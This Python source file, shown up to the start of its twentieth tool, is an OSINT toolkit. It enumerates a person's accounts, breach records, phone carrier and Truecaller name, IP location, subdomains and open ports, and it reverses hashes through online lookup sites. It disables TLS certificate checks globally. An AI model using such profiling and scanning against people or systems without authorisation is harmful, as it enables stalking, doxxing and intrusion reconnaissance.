#!/usr/bin/env python3
"""
═══════════════════════════════════════════════════════════════════
  HUNTERS OSINT SUITE v20 — DM AI EDITION
  Author: DM
  Contact: +254703285246
  35 Tools • Real API Endpoints • Natural Language AI Engine
═══════════════════════════════════════════════════════════════════
"""

import os
import sys
import json
import time
import socket
import ssl
import re
import hashlib
import ipaddress
import subprocess
import random
import math
from datetime import datetime
from urllib.parse import quote_plus, urlparse, parse_qs, unquote

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False
    print("[!] Install requests: pip install requests")

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False

try:
    import dns.resolver
    HAS_DNS = True
except ImportError:
    HAS_DNS = False

try:
    from PIL import Image
    from PIL.ExifTags import TAGS
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

try:
    from http.server import HTTPServer, BaseHTTPRequestHandler
    HTTP_OK = True
except ImportError:
    HTTP_OK = False

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except:
    pass


# ═══════════════════════════════════════════════════════════════════
#  STYLING
# ═══════════════════════════════════════════════════════════════════
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    WHITE   = "\033[97m"


def pause():
    input(f"\n  {C.DIM}[Press Enter] {C.RESET}")


def header(title):
    print(f"\n  {C.CYAN}{'═'*58}{C.RESET}")
    print(f"  {C.BOLD}{C.WHITE}{title}{C.RESET}")
    print(f"  {C.CYAN}{'═'*58}{C.RESET}\n")


def success(msg): print(f"  {C.GREEN}[+]{C.RESET} {msg}")
def info(msg):    print(f"  {C.CYAN}[*]{C.RESET} {msg}")
def warn(msg):    print(f"  {C.YELLOW}[!]{C.RESET} {msg}")
def error(msg):   print(f"  {C.RED}[-]{C.RESET} {msg}")


def banner():
    os.system("clear" if os.name == "posix" else "cls")
    print(f"""{C.CYAN}
╔══════════════════════════════════════════════════════════╗
║                                                          ║
║   ██╗  ██╗██╗   ██╗███╗   ██╗████████╗███████╗██████╗    ║
║   ██║  ██║██║   ██║████╗  ██║╚══██╔══╝██╔════╝██╔══██╗   ║
║   ███████║██║   ██║██╔██╗ ██║   ██║   █████╗  ██████╔╝   ║
║   ██╔══██║██║   ██║██║╚██╗██║   ██║   ██╔══╝  ██╔══██╗   ║
║   ██║  ██║╚██████╔╝██║ ╚████║   ██║   ███████╗██║  ██║   ║
║   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚═╝  ╚═╝   ║
║                                                          ║
║        {C.WHITE}O S I N T   S U I T E   v 2 0 . 0{C.CYAN}              ║
║                                                          ║
║        {C.WHITE}Owner : D M{C.CYAN}                                    ║
║        {C.WHITE}Contact: +254703285246{C.CYAN}                         ║
║        {C.DIM}Real Data • Live APIs • 35 Tools + AI{C.CYAN}          ║
╚══════════════════════════════════════════════════════════╝{C.RESET}
""")


def safe_req(url, method="GET", timeout=12, **kwargs):
    if not HAS_REQUESTS:
        error("requests library missing. Run: pip install requests")
        return None
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.0.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.0.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Connection": "keep-alive",
        }
        kwargs["headers"] = {**headers, **kwargs.get("headers", {})}
        kwargs.setdefault("verify", False)
        if method.upper() == "POST":
            return requests.post(url, timeout=timeout, **kwargs)
        return requests.get(url, timeout=timeout, **kwargs)
    except requests.exceptions.RequestException as e:
        warn(f"Network error: {e}")
        return None


# ═══════════════════════════════════════════════════════════════════
#  AI CONFIGURATION
# ═══════════════════════════════════════════════════════════════════
AI_CONFIG_FILE = os.path.expanduser("~/.hunter_ai_config.json")

DEFAULT_AI_CONFIG = {
    "provider_label": "DM AI",
    "api_url": "",
    "api_key": "",
    "model": "gpt-3.5-turbo",
    "temperature": 0.7,
    "max_tokens": 2048,
    "system_prompt": (
        "You are DM AI, the built-in intelligence core of HUNTERS OSINT SUITE. "
        "Created by DM (contact: +254703285246). You are an expert OSINT analyst. "
        "Provide actionable intelligence. Be concise, technical, and direct. "
        "Never fabricate data."
    ),
}

def load_ai_config():
    cfg = dict(DEFAULT_AI_CONFIG)
    if os.path.exists(AI_CONFIG_FILE):
        try:
            with open(AI_CONFIG_FILE) as f:
                saved = json.load(f)
                cfg.update(saved)
        except:
            pass
    return cfg

def save_ai_config(cfg):
    with open(AI_CONFIG_FILE, 'w') as f:
        json.dump(cfg, f, indent=2)
    success("Configuration saved")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 1: USERNAME OSINT
# ═══════════════════════════════════════════════════════════════════
def username_osint(user=None):
    header("USERNAME OSINT (Live Checks)")
    if not user:
        user = input(f"  {C.WHITE}Enter username: {C.RESET}").strip()
    if not user:
        error("No username"); return

    platforms = {
        "Instagram":  f"https://www.instagram.com/{user}/",
        "Twitter/X":  f"https://x.com/{user}",
        "GitHub":     f"https://github.com/{user}",
        "TikTok":     f"https://www.tiktok.com/@{user}",
        "Reddit":     f"https://www.reddit.com/user/{user}",
        "Pinterest":  f"https://www.pinterest.com/{user}/",
        "Tumblr":     f"https://{user}.tumblr.com",
        "Medium":     f"https://medium.com/@{user}",
        "YouTube":    f"https://www.youtube.com/@{user}",
        "LinkedIn":   f"https://www.linkedin.com/in/{user}",
        "Telegram":   f"https://t.me/{user}",
        "Twitch":     f"https://www.twitch.tv/{user}",
        "Steam":      f"https://steamcommunity.com/id/{user}",
        "SoundCloud": f"https://soundcloud.com/{user}",
        "DeviantArt": f"https://{user}.deviantart.com",
        "GitLab":     f"https://gitlab.com/{user}",
        "Keybase":    f"https://keybase.io/{user}",
        "Patreon":    f"https://www.patreon.com/{user}",
        "Spotify":    f"https://open.spotify.com/user/{user}",
        "Flickr":     f"https://www.flickr.com/people/{user}/",
    }

    found = []
    for name, url in platforms.items():
        r = safe_req(url, timeout=8, allow_redirects=True)
        if r is None:
            continue
        final = r.url
        if r.status_code == 200 and url in final:
            success(f"{name:<15} {C.GREEN}EXISTS{C.RESET} → {url}")
            found.append(name)
        elif r.status_code == 404:
            pass
        elif r.status_code == 429:
            warn(f"{name:<15} RATE LIMITED")
        time.sleep(0.4)

    print(f"\n  {C.BOLD}Found on {len(found)} platforms{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 2: EMAIL OSINT
# ═══════════════════════════════════════════════════════════════════
def email_osint(email=None):
    header("EMAIL OSINT (Real Sources)")
    if not email:
        email = input(f"  {C.WHITE}Enter email: {C.RESET}").strip().lower()
    if "@" not in email:
        error("Invalid email"); return

    print(f"  Target: {C.WHITE}{email}{C.RESET}\n")

    md5_hash = hashlib.md5(email.encode()).hexdigest()
    grav_url = f"https://www.gravatar.com/avatar/{md5_hash}?d=404"
    r = safe_req(grav_url, timeout=8)
    if r and r.status_code == 200:
        success(f"Gravatar profile exists → https://www.gravatar.com/{md5_hash}")
    else:
        info("No Gravatar found")

    hibp_url = f"https://haveibeenpwned.com/api/v3/breachedaccount/{quote_plus(email)}?truncateResponse=false"
    r = safe_req(hibp_url, headers={"hibp-api-key": ""}, timeout=10)
    if r:
        if r.status_code == 200:
            try:
                data = r.json()
                warn(f"Found in {len(data)} breach(es)!")
                for breach in data[:5]:
                    print(f"    {C.RED}•{C.RESET} {breach.get('Name')} ({breach.get('BreachDate')}) — {breach.get('PwnCount',0):,} accounts")
            except:
                pass
        elif r.status_code == 404:
            success("No breaches found on HaveIBeenPwned")
        elif r.status_code == 401:
            info("HIBP requires API key for detailed results")
            print(f"    Manual: https://haveibeenpwned.com/account/{email}")

    r = safe_req(f"https://emailrep.io/{email}", timeout=10)
    if r and r.status_code == 200:
        try:
            d = r.json()
            if d.get("details"):
                deets = d["details"]
                print(f"\n  {C.BOLD}EmailRep Intelligence:{C.RESET}")
                print(f"    {C.CYAN}Deliverable:{C.RESET} {deets.get('deliverable')}")
                print(f"    {C.CYAN}Suspicious:{C.RESET}  {deets.get('suspicious')}")
                print(f"    {C.CYAN}Reputation:{C.RESET}  {d.get('reputation', 'unknown')}")
                print(f"    {C.CYAN}References:{C.RESET}  {d.get('references', 0)}")
        except:
            pass

    domain = email.split("@")[1]
    info(f"Domain: {domain}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 3: PHONE OSINT
# ═══════════════════════════════════════════════════════════════════
def phone_osint(num=None):
    header("PHONE NUMBER OSINT (Verified)")
    if not num:
        raw = input(f"  {C.WHITE}Enter number (e.g. +254703285246): {C.RESET}").strip()
    else:
        raw = num
    if not raw:
        error("No number"); return

    num = re.sub(r'[^\d+]', '', raw)
    if not num.startswith("+"):
        if num.startswith("0") and len(num) == 10:
            num = "+254" + num[1:]
            info(f"Normalized to {num} (Kenya)")
        elif num.startswith("7") and len(num) == 9:
            num = "+254" + num
            info(f"Normalized to {num} (Kenya)")
        else:
            warn("Number should include country code (e.g. +254...)")

    print(f"\n  {C.BOLD}Number:{C.RESET} {num}\n")

    digits_only = num.replace("+", "")
    tc_url = f"https://www.truecaller.com/search/{digits_only}"
    r = safe_req(tc_url, timeout=10)
    if r and r.status_code == 200 and HAS_BS4:
        soup = BeautifulSoup(r.text, "html.parser")
        title = soup.title.string if soup.title else ""
        if title and "Truecaller" not in title:
            success(f"Truecaller name hint: {C.WHITE}{title.strip()}{C.RESET}")
        else:
            info("Truecaller loaded but no public name data")

    wa = f"https://wa.me/{digits_only}"
    r = safe_req(wa, timeout=8)
    if r and r.status_code == 200:
        success(f"WhatsApp active → {wa}")

    r = safe_req(f"https://api.numlookupapi.com/v1/validate/{num}?apikey=demo", timeout=10)
    if r and r.status_code == 200:
        try:
            d = r.json()
            print(f"\n  {C.BOLD}Carrier Data:{C.RESET}")
            print(f"    {C.CYAN}Valid:{C.RESET}       {d.get('valid')}")
            print(f"    {C.CYAN}Carrier:{C.RESET}     {d.get('carrier')}")
            print(f"    {C.CYAN}Line Type:{C.RESET}   {d.get('line_type')}")
            print(f"    {C.CYAN}Country:{C.RESET}     {d.get('country_name')} ({d.get('country_code')})")
            print(f"    {C.CYAN}Location:{C.RESET}    {d.get('location')}")
        except:
            pass
    else:
        if num.startswith("+254"):
            success("Country: Kenya (+254)")
            prefix = num[4:6] if len(num) > 5 else ""
            carriers = {
                "70": "Safaricom", "71": "Safaricom", "72": "Safaricom",
                "79": "Safaricom", "74": "Safaricom (Faiba)",
                "10": "Airtel", "11": "Airtel", "73": "Airtel",
                "75": "Airtel", "76": "Equitel", "77": "Telkom"
            }
            if prefix in carriers:
                success(f"Likely Carrier: {carriers[prefix]}")

    info(f"Google Dork: https://www.google.com/search?q=\"{num}\"")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 4: IP OSINT
# ═══════════════════════════════════════════════════════════════════
def ip_osint(target=None):
    header("IP ADDRESS OSINT (Live)")
    if not target:
        target = input(f"  {C.WHITE}Enter IP or domain: {C.RESET}").strip()
    if not target:
        error("Empty"); return

    try:
        ipaddress.ip_address(target)
        ip = target
    except ValueError:
        try:
            ip = socket.gethostbyname(target)
            info(f"Resolved {target} → {ip}")
        except:
            error("Invalid IP or unreachable domain"); return

    r = safe_req(f"http://ip-api.com/json/{ip}?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,reverse,mobile,proxy,hosting,query", timeout=10)
    if r and r.status_code == 200:
        d = r.json()
        if d.get("status") == "success":
            print(f"  {C.BOLD}ip-api Results:{C.RESET}\n")
            print(f"    {C.CYAN}IP:{C.RESET}          {d.get('query')}")
            print(f"    {C.CYAN}Country:{C.RESET}     {d.get('country')}")
            print(f"    {C.CYAN}Region:{C.RESET}      {d.get('regionName')}")
            print(f"    {C.CYAN}City:{C.RESET}        {d.get('city')}")
            print(f"    {C.CYAN}ZIP:{C.RESET}         {d.get('zip')}")
            print(f"    {C.CYAN}Lat/Lon:{C.RESET}     {d.get('lat')}, {d.get('lon')}")
            print(f"    {C.CYAN}Timezone:{C.RESET}    {d.get('timezone')}")
            print(f"    {C.CYAN}ISP:{C.RESET}         {d.get('isp')}")
            print(f"    {C.CYAN}Organization:{C.RESET} {d.get('org')}")
            print(f"    {C.CYAN}AS:{C.RESET}          {d.get('as')}")
            print(f"    {C.CYAN}Reverse DNS:{C.RESET} {d.get('reverse') or 'N/A'}")
            print(f"    {C.CYAN}Mobile:{C.RESET}      {'Yes' if d.get('mobile') else 'No'}")
            print(f"    {C.CYAN}Proxy/VPN:{C.RESET}   {'Yes' if d.get('proxy') else 'No'}")
            print(f"    {C.CYAN}Hosting:{C.RESET}     {'Yes' if d.get('hosting') else 'No'}")
            if d.get('lat') and d.get('lon'):
                print(f"\n    {C.DIM}Maps: https://www.google.com/maps?q={d['lat']},{d['lon']}{C.RESET}")
        else:
            error(f"ip-api error: {d.get('message')}")

    print(f"\n  {C.BOLD}ipinfo.io Fallback:{C.RESET}\n")
    r = safe_req(f"https://ipinfo.io/{ip}/json", timeout=10)
    if r and r.status_code == 200:
        d = r.json()
        print(f"    {C.CYAN}Hostname:{C.RESET} {d.get('hostname')}")
        print(f"    {C.CYAN}Org:{C.RESET}      {d.get('org')}")
        loc = d.get('loc')
        if loc:
            print(f"    {C.CYAN}Loc:{C.RESET}      {loc}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 5: DNS LOOKUP
# ═══════════════════════════════════════════════════════════════════
def dns_lookup(domain=None):
    header("DNS LOOKUP (Live)")
    if not domain:
        domain = input(f"  {C.WHITE}Enter domain: {C.RESET}").strip()
    if not domain:
        error("Empty"); return

    if HAS_DNS:
        types = ["A", "AAAA", "MX", "TXT", "NS", "SOA", "CNAME"]
        for rtype in types:
            try:
                ans = dns.resolver.resolve(domain, rtype)
                for a in ans:
                    print(f"  {C.CYAN}{rtype:<8}{C.RESET} {a}")
            except dns.resolver.NoAnswer:
                pass
            except dns.resolver.NXDOMAIN:
                error("Domain does not exist"); return
            except Exception:
                pass
    else:
        info("Using Google DoH (install dnspython for better results)")
        for rtype in ["A", "MX", "TXT", "NS"]:
            r = safe_req(f"https://dns.google/resolve?name={domain}&type={rtype}", timeout=8)
            if r and r.status_code == 200:
                try:
                    d = r.json()
                    for ans in d.get("Answer", []):
                        print(f"  {C.CYAN}{rtype:<8}{C.RESET} {ans.get('data')}")
                except:
                    pass


# ═══════════════════════════════════════════════════════════════════
#  TOOL 6: SUBDOMAIN FINDER
# ═══════════════════════════════════════════════════════════════════
def subdomain_finder(domain=None):
    header("SUBDOMAIN FINDER (Live DNS)")
    if not domain:
        domain = input(f"  {C.WHITE}Enter domain: {C.RESET}").strip().replace("https://","").replace("http://","").strip("/")
    if not domain:
        error("Empty"); return

    subs = [
        "www","mail","ftp","localhost","webmail","smtp","pop","ns1","ns2",
        "cpanel","whm","autodiscover","autoconfig","m","imap","test","ns",
        "blog","dev","api","beta","news","shop","admin","portal","vpn",
        "remote","host","web","www2","proxy","exchange","cloud","img",
        "cdn","static","assets","media","support","forums","m1","m2"
    ]

    found = []
    print(f"  Testing {len(subs)} subdomains...\n")
    for sub in subs:
        full = f"{sub}.{domain}"
        try:
            ip = socket.gethostbyname(full)
            success(f"{full:<45} → {ip}")
            found.append(full)
        except socket.gaierror:
            pass
    print(f"\n  {C.BOLD}Found: {len(found)}{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 7: WHOIS / RDAP
# ═══════════════════════════════════════════════════════════════════
def whois_lookup(domain=None):
    header("WHOIS / RDAP (Live)")
    if not domain:
        domain = input(f"  {C.WHITE}Enter domain: {C.RESET}").strip()
    if not domain:
        error("Empty"); return

    r = safe_req(f"https://rdap.org/domain/{domain}", timeout=15)
    if r is not None and r.status_code == 200:
        try:
            d = r.json()
            print(f"  {C.BOLD}RDAP Results:{C.RESET}\n")
            print(f"    {C.CYAN}Domain:{C.RESET} {d.get('ldhName')}")

            for ev in d.get("events", []):
                print(f"    {C.CYAN}{ev.get('eventAction')}:{C.RESET} {ev.get('eventDate','')[:10]}")

            ns_list = [n.get('ldhName') for n in d.get('nameservers',[]) if n.get('ldhName')]
            if ns_list:
                print(f"    {C.CYAN}Nameservers:{C.RESET} {', '.join(ns_list)}")
        except Exception as e:
            warn(f"RDAP parse error: {e}")

    try:
        result = subprocess.run(["whois", domain], capture_output=True, text=True, timeout=10)
        if result.stdout:
            lines = result.stdout.splitlines()
            printed = 0
            for line in lines:
                if any(x in line.lower() for x in ["domain name", "registrant", "name server", "creation date", "updated date", "expiration date", "registry", "registrar"]):
                    print(f"    {C.CYAN}{line.strip()}{C.RESET}")
                    printed += 1
            if printed == 0 and lines:
                for line in lines[:25]:
                    if ":" in line:
                        print(f"    {line.strip()}")
    except FileNotFoundError:
        info("System 'whois' command not found (install whois package)")
    except subprocess.TimeoutExpired:
        pass


# ═══════════════════════════════════════════════════════════════════
#  TOOL 8: SOCIAL MEDIA OSINT
# ═══════════════════════════════════════════════════════════════════
def social_media_osint(name=None):
    header("SOCIAL MEDIA OSINT (Dork Links)")
    if not name:
        name = input(f"  {C.WHITE}Full name: {C.RESET}").strip()
    if not name:
        error("Empty"); return

    q = quote_plus(name)
    links = [
        ("Google",       f"https://www.google.com/search?q=\"{q}\""),
        ("Facebook",     f"https://www.facebook.com/search/people/?q={q}"),
        ("LinkedIn",     f"https://www.linkedin.com/search/results/people/?keywords={q}"),
        ("Twitter/X",    f"https://x.com/search?q={q}"),
        ("Instagram",    f"https://www.instagram.com/explore/tags/{q.replace('+','')}/"),
        ("TikTok",       f"https://www.tiktok.com/search?q={q}"),
        ("YouTube",      f"https://www.youtube.com/results?search_query={q}"),
        ("Reddit",       f"https://www.reddit.com/search?q={q}"),
        ("Pinterest",    f"https://www.pinterest.com/search/pins/?q={q}"),
    ]
    for n, url in links:
        print(f"  {C.CYAN}{n:<15}{C.RESET} {url}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 9: IMAGE EXIF
# ═══════════════════════════════════════════════════════════════════
def image_meta_osint(url=None):
    header("IMAGE EXIF EXTRACTOR (Real)")
    if not url:
        url = input(f"  {C.WHITE}Image URL: {C.RESET}").strip()
    if not url:
        error("Empty"); return

    r = safe_req(url, timeout=15)
    if not r or r.status_code != 200:
        error("Could not download image"); return

    tmp = os.path.join(os.environ.get("TMPDIR", os.getcwd()), "hunters_img_tmp")
    with open(tmp, "wb") as f:
        f.write(r.content)

    if not HAS_PIL:
        error("Install Pillow: pip install Pillow")
        try: os.remove(tmp)
        except: pass
        return

    try:
        img = Image.open(tmp)
        print(f"  Format: {img.format} | Mode: {img.mode} | Size: {img.size}")
        exif = img._getexif()
        if exif:
            print(f"\n  {C.BOLD}EXIF Data:{C.RESET}\n")
            for tag_id, value in exif.items():
                tag = TAGS.get(tag_id, tag_id)
                if "GPSInfo" in str(tag):
                    warn(f"GPS data present: {value}")
                if isinstance(value, (int, str, float)):
                    print(f"    {C.CYAN}{str(tag):<25}{C.RESET} {value}")
        else:
            info("No EXIF data")
    except Exception as e:
        error(f"EXIF error: {e}")
    finally:
        try: os.remove(tmp)
        except: pass


# ═══════════════════════════════════════════════════════════════════
#  TOOL 10: PORT SCANNER
# ═══════════════════════════════════════════════════════════════════
def port_scanner(target=None):
    header("PORT SCANNER (Live)")
    if not target:
        target = input(f"  {C.WHITE}Target IP/Domain: {C.RESET}").strip()
    if not target:
        error("Empty"); return

    try:
        ip = socket.gethostbyname(target)
    except:
        error("Cannot resolve"); return

    ports = {
        21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",80:"HTTP",
        110:"POP3",143:"IMAP",443:"HTTPS",445:"SMB",3306:"MySQL",
        3389:"RDP",5432:"PostgreSQL",5900:"VNC",8080:"HTTP-Alt"
    }
    open_ports = []
    print(f"  Scanning {ip}...\n")
    for port, svc in ports.items():
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1.2)
        if s.connect_ex((ip, port)) == 0:
            success(f"Port {port:<5} OPEN   {svc}")
            open_ports.append(port)
        s.close()
    print(f"\n  {C.BOLD}Open: {len(open_ports)}{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 11: SSL/TLS CHECKER
# ═══════════════════════════════════════════════════════════════════
def ssl_checker(host=None):
    header("SSL/TLS CERTIFICATE CHECKER (Live)")
    if not host:
        host = input(f"  {C.WHITE}Hostname: {C.RESET}").strip()
    if not host:
        error("Empty"); return

    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host, 443), timeout=10) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                cert = ssock.getpeercert()
                print(f"  {C.BOLD}Certificate:{C.RESET}\n")
                subj = dict(x[0] for x in cert.get("subject",()))
                print(f"    {C.CYAN}Subject:{C.RESET}  {subj.get('commonName')}")
                iss = dict(x[0] for x in cert.get("issuer",()))
                print(f"    {C.CYAN}Issuer:{C.RESET}   {iss.get('organizationName')}")
                print(f"    {C.CYAN}NotBefore:{C.RESET} {cert.get('notBefore')}")
                print(f"    {C.CYAN}NotAfter:{C.RESET}  {cert.get('notAfter')}")
                print(f"    {C.CYAN}Version:{C.RESET}  {ssock.version()}")

                try:
                    expiry = datetime.strptime(cert.get("notAfter"), "%b %d %H:%M:%S %Y %Z")
                    days = (expiry - datetime.now()).days
                    if days < 0:
                        error(f"EXPIRED {abs(days)} days ago")
                    else:
                        success(f"Valid for {days} days")
                except:
                    pass

                san = cert.get("subjectAltName",[])
                if san:
                    print(f"\n    {C.BOLD}SANs:{C.RESET}")
                    for t, v in san[:10]:
                        print(f"      • {v}")
    except ssl.SSLError as e:
        error(f"SSL Error: {e}")
    except socket.timeout:
        error("Connection timeout")
    except Exception as e:
        error(f"Error: {e}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 12: PASTEBIN SEARCH
# ═══════════════════════════════════════════════════════════════════
def pastebin_search(term=None):
    header("PASTEBIN SEARCH (Live)")
    if not term:
        term = input(f"  {C.WHITE}Search term: {C.RESET}").strip()
    if not term:
        error("Empty"); return

    url = f"https://pastebin.com/search?q={quote_plus(term)}"
    r = safe_req(url, timeout=12)
    if r is None:
        warn("Could not reach Pastebin")
        return
    if r.status_code == 200 and HAS_BS4:
        soup = BeautifulSoup(r.text, "html.parser")
        results = soup.select(".paste_item a, .search_result a")
        if not results:
            results = soup.find_all("a", href=re.compile(r"^/[^/]+$"))
        printed = 0
        for a in results:
            href = a.get("href","")
            text = a.text.strip()
            if href.startswith("/") and len(text) > 2 and printed < 15:
                print(f"  • {C.WHITE}{text}{C.RESET}")
                print(f"    {C.DIM}https://pastebin.com{href}{C.RESET}")
                printed += 1
        if printed == 0:
            warn("Pastebin may be blocking automated requests.")
    else:
        warn("Could not reach Pastebin (bot protection).")
    print(f"\n  Manual search: {url}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 13: PASTEBIN LEAK SEARCH (REAL PSBDMP)
# ═══════════════════════════════════════════════════════════════════
def pastebin_leak_search(term=None):
    header("PASTEBIN LEAK SEARCH (psbdmp.ws)")
    if not term:
        term = input(f"  {C.WHITE}Search term/email: {C.RESET}").strip()
    if not term:
        error("Empty"); return

    info("Querying psbdmp.ws...")
    try:
        r = safe_req(f"https://psbdmp.ws/api/v3/search/{quote_plus(term)}", timeout=20)
        if not r:
            return
        data = r.json()
        dumps = data.get('data',[]) if isinstance(data,dict) else data
        if dumps and len(dumps) > 0:
            success(f"Found {len(dumps)} pastebin dumps:")
            for d in dumps[:10]:
                pid = d.get('_id', d.get('id', ''))
                print(f"    {C.CYAN}https://psbdmp.ws/v2/dump/{pid}{C.RESET} | {str(d.get('title',''))[:50]}")
        else:
            warn("No dumps found")
    except Exception as e:
        error(f"Error: {e}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 14: DATA BREACH CHECK
# ═══════════════════════════════════════════════════════════════════
def breach_check(email=None):
    header("DATA BREACH CHECKER (Live)")
    if not email:
        email = input(f"  {C.WHITE}Email: {C.RESET}").strip().lower()
    if "@" not in email:
        error("Invalid"); return

    info("Checking HaveIBeenPwned...")
    r = safe_req(f"https://haveibeenpwned.com/api/v3/breachedaccount/{quote_plus(email)}",
                 headers={"hibp-api-key":""}, timeout=10)
    if r:
        if r.status_code == 200:
            try:
                breaches = r.json()
                warn(f"Found in {len(breaches)} breach(es)!")
                for b in breaches[:5]:
                    print(f"    {C.RED}•{C.RESET} {b.get('Name')} ({b.get('BreachDate')})")
            except:
                pass
        elif r.status_code == 404:
            success("No breaches found")
        elif r.status_code == 401:
            warn("HIBP API key required for full lookup")
        else:
            info(f"HIBP returned {r.status_code}")

    r = safe_req(f"https://emailrep.io/{email}", timeout=10)
    if r and r.status_code == 200:
        try:
            d = r.json()
            rep = d.get('reputation','unknown')
            suspicious = d.get('details',{}).get('suspicious',False)
            print(f"\n  EmailRep: reputation={rep}, suspicious={suspicious}")
        except:
            pass


# ═══════════════════════════════════════════════════════════════════
#  TOOL 15: PASSWORD LEAK CHECK
# ═══════════════════════════════════════════════════════════════════
def password_leak_check(pwd=None):
    header("PASSWORD LEAK CHECKER (Real k-Anonymity)")
    if not pwd:
        pwd = input(f"  {C.WHITE}Password (hidden): {C.RESET}").strip()
    if not pwd:
        error("Empty"); return

    sha1 = hashlib.sha1(pwd.encode()).hexdigest().upper()
    prefix, suffix = sha1[:5], sha1[5:]

    r = safe_req(f"https://api.pwnedpasswords.com/range/{prefix}", timeout=10)
    if r and r.status_code == 200:
        found = False
        for line in r.text.splitlines():
            if ":" in line:
                suf, count = line.split(":", 1)
                if suf.strip() == suffix:
                    warn(f"Password found in {int(count):,} breaches!")
                    found = True
                    break
        if not found:
            success("Password NOT found in known breaches")
    else:
        error("Could not query Pwned Passwords API")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 16: HASH CRACKER
# ═══════════════════════════════════════════════════════════════════
def hash_cracker(h=None):
    header("HASH CRACKER (Live Lookups)")
    if not h:
        h = input(f"  {C.WHITE}Hash: {C.RESET}").strip().lower()
    if not h:
        error("Empty"); return

    types = {32:"MD5", 40:"SHA1", 64:"SHA256"}
    print(f"  Length: {len(h)} → Likely {types.get(len(h), 'Unknown')}\n")

    if len(h) == 32:
        r = safe_req(f"https://www.nitrxgen.net/md5db/{h}", timeout=10)
        if r and r.status_code == 200:
            txt = r.text.strip()
            if txt and "Not Found" not in txt and len(txt) < 200:
                success(f"MD5 Cracked: {C.WHITE}{txt}{C.RESET}")
                return

    if HAS_BS4:
        r = safe_req(f"https://hashtoolkit.com/reverse-hash/?hash={h}", timeout=10)
        if r and r.status_code == 200:
            soup = BeautifulSoup(r.text, "html.parser")
            span = soup.find("span", {"title": "decrypted md5 hash"})
            if span:
                success(f"Hash Cracked: {C.WHITE}{span.text.strip()}{C.RESET}")
                return

    info("Hash not found in online databases. Try https://crackstation.net")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 17: URL EXPANDER
# ═══════════════════════════════════════════════════════════════════
def url_expand(url=None):
    header("URL SHORTENER EXPANDER (Live)")
    if not url:
        url = input(f"  {C.WHITE}Short URL: {C.RESET}").strip()
    if not url:
        error("Empty"); return
    if not url.startswith("http"):
        url = "https://" + url

    try:
        r = requests.get(url, timeout=10, allow_redirects=True, headers={"User-Agent":"Mozilla/5.0"}, verify=False)
        final = r.url
        if final != url:
            success(f"Expanded → {C.WHITE}{final}{C.RESET}")
            p = urlparse(final)
            print(f"\n  {C.CYAN}Scheme:{C.RESET} {p.scheme}")
            print(f"  {C.CYAN}Domain:{C.RESET} {p.netloc}")
            print(f"  {C.CYAN}Path:{C.RESET}   {p.path}")
        else:
            info("No redirect detected")
    except Exception as e:
        error(f"Error: {e}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 18: HTTP HEADERS
# ═══════════════════════════════════════════════════════════════════
def http_headers(url=None):
    header("HTTP HEADER GRABBER (Live)")
    if not url:
        url = input(f"  {C.WHITE}URL: {C.RESET}").strip()
    if not url:
        error("Empty"); return
    if not url.startswith("http"):
        url = "https://" + url

    r = safe_req(url, timeout=10)
    if not r:
        return

    print(f"  Status: {r.status_code}\n")
    for k, v in r.headers.items():
        col = C.YELLOW if k.lower() in ["server","x-powered-by","set-cookie"] else C.CYAN
        print(f"  {col}{k:<30}{C.RESET} {v}")

    sec = ["Strict-Transport-Security","X-Frame-Options","Content-Security-Policy","X-Content-Type-Options"]
    print(f"\n  {C.BOLD}Security Headers:{C.RESET}")
    for h in sec:
        if h in r.headers:
            success(f"{h} present")
        else:
            warn(f"{h} MISSING")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 19: EMAIL VALIDATOR
# ═══════════════════════════════════════════════════════════════════
def email_validator(email=None):
    header("EMAIL VALIDATOR (Live DNS)")
    if not email:
        email = input(f"  {C.WHITE}Email: {C.RESET}").strip()
    if "@" not in email:
        error("Invalid"); return

    if re.match(r'^[\w\.-]+@[\w\.-]+\.\w+$', email):
        success("Syntax valid")
    else:
        error("Syntax invalid")

    domain = email.split("@")[1]
    if HAS_DNS:
        try:
            ans = dns.resolver.resolve(domain, "MX")
            success(f"MX records found ({len(ans)}):")
            for a in ans:
                print(f"    {C.CYAN}•{C.RESET} {a.exchange} (prio {a.preference})")
        except Exception:
            warn("No MX records")
    else:
        info("Install dnspython for MX checks")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 20: GEO-IP LOOKUP
# ═══════════════════════════════════════════════════════════════════
def geo_ip_lookup(ip=None):
